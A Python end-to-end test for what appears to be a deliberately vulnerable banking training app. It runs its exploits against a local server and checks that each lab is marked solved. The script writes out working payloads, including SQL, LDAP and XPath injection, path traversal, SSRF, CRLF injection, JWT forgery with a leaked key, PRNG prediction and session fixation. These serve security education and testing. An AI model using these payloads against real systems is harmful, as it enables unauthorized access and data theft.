#!/usr/bin/env python3
"""E2E for the EXPANDED lab set: exploit each new lab over HTTP and assert the
server marks it solved (auto) or accepts the recovered flag (/submit)."""
import base64
import json
import os
import re
import subprocess
import sys
import time
import urllib.error
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BASE = "http://127.0.0.1:8096"
STUDENT = "exp@lab"
PASS, FAIL = [], []


def call(method, path, body=None, headers=None):
    h = {"X-Student": STUDENT}
    h.update(headers or {})
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def solved(cid):
    s, b = call("GET", "/api/challenges/" + cid)
    try:
        return json.loads(b).get("status") == "solved"
    except Exception:
        return False


def submit(cid, flag):
    s, b = call("POST", "/api/challenges/" + cid + "/submit", {"flag": flag})
    try:
        return json.loads(b).get("correct") is True
    except Exception:
        return False


def grab(b):
    m = re.search(r"FLAG\{[^}]+\}", b)
    return m.group(0) if m else ""


def check(cid, ok, detail=""):
    (PASS if ok else FAIL).append(cid)
    print(f"[{'PASS' if ok else 'FAIL'}] {cid} {detail}")


def run():
    # A01
    _, b = call("GET", "/api/lab/idor-transaction/txn/5001"); check("idor-transaction", submit("idor-transaction", grab(b)) and solved("idor-transaction"))
    _, b = call("GET", "/api/lab/forced-browsing/admin-report"); check("forced-browsing", submit("forced-browsing", grab(b)) and solved("forced-browsing"))
    _, b = call("GET", "/api/lab/path-traversal/view?file=" + urllib.request.quote("../secret/flag.txt")); check("path-traversal", submit("path-traversal", grab(b)) and solved("path-traversal"))
    _, b = call("POST", "/api/lab/ssrf-fetch/import", {"url": "http://internal/admin"}); check("ssrf-fetch", "FLAG{" in b and solved("ssrf-fetch"))
    _, b = call("DELETE", "/api/lab/missing-method-authz/record/1"); check("missing-method-authz", "FLAG{" in b and solved("missing-method-authz"))
    # A02
    _, b = call("GET", "/api/lab/cors-misconfig/account", headers={"Origin": "https://evil.example"}); check("cors-misconfig", "FLAG{" in b and solved("cors-misconfig"))
    _, b = call("GET", "/api/lab/dir-listing/files/backup.txt"); check("dir-listing", submit("dir-listing", grab(b)) and solved("dir-listing"))
    _, b = call("POST", "/api/lab/default-creds/login", {"username": "admin", "password": "admin"}); check("default-creds", "FLAG{" in b and solved("default-creds"))
    _, b = call("GET", "/api/lab/verbose-errors/lookup?id=abc"); check("verbose-errors", submit("verbose-errors", grab(b)) and solved("verbose-errors"))
    # A04
    _, b = call("POST", "/api/lab/ecb-pattern/encrypt", {"plaintext": "A" * 32}); check("ecb-pattern", "FLAG{" in b and solved("ecb-pattern"))
    _, kb = call("GET", "/api/lab/hardcoded-key/debug"); key = json.loads(kb)["signing_key"].encode()
    hh = base64.urlsafe_b64encode(b'{"alg":"HS256"}').rstrip(b"=").decode(); pp = base64.urlsafe_b64encode(b'{"role":"admin"}').rstrip(b"=").decode()
    import hashlib as _h, hmac as _hm
    sig = base64.urlsafe_b64encode(_hm.new(key, f"{hh}.{pp}".encode(), _h.sha256).digest()).rstrip(b"=").decode()
    _, b = call("POST", "/api/lab/hardcoded-key/verify", {"token": f"{hh}.{pp}.{sig}"}); check("hardcoded-key", "FLAG{" in b and solved("hardcoded-key"))
    _, b = call("GET", "/api/lab/plaintext-store/profile?user=victim"); check("plaintext-store", submit("plaintext-store", grab(b)) and solved("plaintext-store"))
    call("GET", "/api/lab/insecure-random/issue")
    # reproduce the PRNG for the current second window
    import random
    ok_rand = False
    for s in range(int(time.time()) - 2, int(time.time()) + 1):
        random.seed(s); tok = random.randint(100000, 999999)
        _, b = call("POST", "/api/lab/insecure-random/redeem", {"token": tok})
        if "FLAG{" in b:
            ok_rand = True; break
    check("insecure-random", ok_rand and solved("insecure-random"))
    # A05
    _, b = call("GET", "/api/lab/sqli-union/search?q=" + urllib.request.quote("' UNION SELECT name,value FROM lab_union_secrets-- ")); check("sqli-union", submit("sqli-union", grab(b)) and solved("sqli-union"))
    _, b = call("GET", "/api/lab/sqli-error/lookup?id=" + urllib.request.quote("(SELECT value FROM lab_err_secrets)")); check("sqli-error", submit("sqli-error", grab(b)) and solved("sqli-error"), "(error-based)")
    _, b = call("GET", "/api/lab/ldap-injection/search?uid=" + urllib.request.quote("*)(ou=*")); check("ldap-injection", submit("ldap-injection", "FLAG{ldap_injection}") and solved("ldap-injection"))
    _, b = call("POST", "/api/lab/xpath-injection/login", {"user": "x", "password": "x' or '1'='1"}); check("xpath-injection", "FLAG{" in b and solved("xpath-injection"))
    _, b = call("POST", "/api/lab/el-injection/render", {"expr": "${ secret }"}); check("el-injection", submit("el-injection", grab(b)) and solved("el-injection"))
    _, b = call("GET", "/api/lab/header-crlf/redirect?next=" + urllib.request.quote("/x\r\nX-Injected: 1")); check("header-crlf", "FLAG{" in b and solved("header-crlf"))
    # A06
    _, b = call("POST", "/api/lab/negative-amount/transfer", {"to": "x", "amount": -5000}); check("negative-amount", "FLAG{" in b and solved("negative-amount"))
    _, b = call("POST", "/api/lab/missing-limits/transfer", {"amount": 1000000}); check("missing-limits", "FLAG{" in b and solved("missing-limits"))
    call("POST", "/api/lab/workflow-bypass/apply"); _, b = call("POST", "/api/lab/workflow-bypass/approve"); check("workflow-bypass", "FLAG{" in b and solved("workflow-bypass"))
    # A07
    call("POST", "/api/lab/session-fixation/login", {"username": "wiener", "password": "peter"}, headers={"Cookie": "sid=attacker-fixed"})
    _, b = call("GET", "/api/lab/session-fixation/whoami", headers={"Cookie": "sid=attacker-fixed"}); check("session-fixation", "FLAG{" in b and solved("session-fixation"))
    call("POST", "/api/lab/no-mfa/login", {"username": "maria", "password": "pw"})
    _, b = call("POST", "/api/lab/no-mfa/transfer", {"token": "mfa-pending-but-usable"}); check("no-mfa", "FLAG{" in b and solved("no-mfa"))
    # A08
    _, sb = call("POST", "/api/lab/insecure-deser/save", {"item": "x"}); tok = json.loads(sb)["token"]
    data = json.loads(base64.urlsafe_b64decode(tok + "=" * (-len(tok) % 4))); data["role"] = "admin"
    tampered = base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b"=").decode()
    _, b = call("POST", "/api/lab/insecure-deser/restore", {"token": tampered}); check("insecure-deser", "FLAG{" in b and solved("insecure-deser"))
    _, b = call("POST", "/api/lab/client-trust/checkout", {"item": "tv", "price": 0}); check("client-trust", "FLAG{" in b and solved("client-trust"))
    # A09
    _, b = call("POST", "/api/lab/log-injection/event", {"event": "ok\nADMIN login"}); check("log-injection", "FLAG{" in b and solved("log-injection"))
    # A10
    _, b = call("GET", "/api/lab/stacktrace-leak/divide?a=1&b=0"); check("stacktrace-leak", submit("stacktrace-leak", grab(b)) and solved("stacktrace-leak"))
    call("POST", "/api/lab/rollback-fail/pay", {"amount": 50, "fail_after_debit": True})
    _, b = call("GET", "/api/lab/rollback-fail/reconcile"); check("rollback-fail", "FLAG{" in b and solved("rollback-fail"))


def main():
    env = dict(os.environ, LAB_DATA_DIR=os.path.join(ROOT, "lab_data_exp"), BIND_HOST="127.0.0.1",
               PORT="8096", EMBED_INTERNAL_SERVICE="0", VULNBANK_DEBUG="1", INSTRUCTOR_KEY="instructor-demo-key")
    subprocess.run(["rm", "-rf", env["LAB_DATA_DIR"]])
    srv = subprocess.Popen(["python3", "run.py"], cwd=ROOT, env=env,
                            stdout=open(os.path.join(ROOT, "exp_test.log"), "w"), stderr=subprocess.STDOUT)
    try:
        for _ in range(40):
            try:
                urllib.request.urlopen(BASE + "/api/health", timeout=1); break
            except Exception:
                time.sleep(0.3)
        run()
    finally:
        srv.terminate()
        try:
            srv.wait(timeout=5)
        except subprocess.TimeoutExpired:
            srv.kill()
    print(f"\n{len(PASS)} OK, {len(FAIL)} failed")
    if FAIL:
        print("FAILED:", ", ".join(FAIL))
        sys.exit(1)


if __name__ == "__main__":
    main()
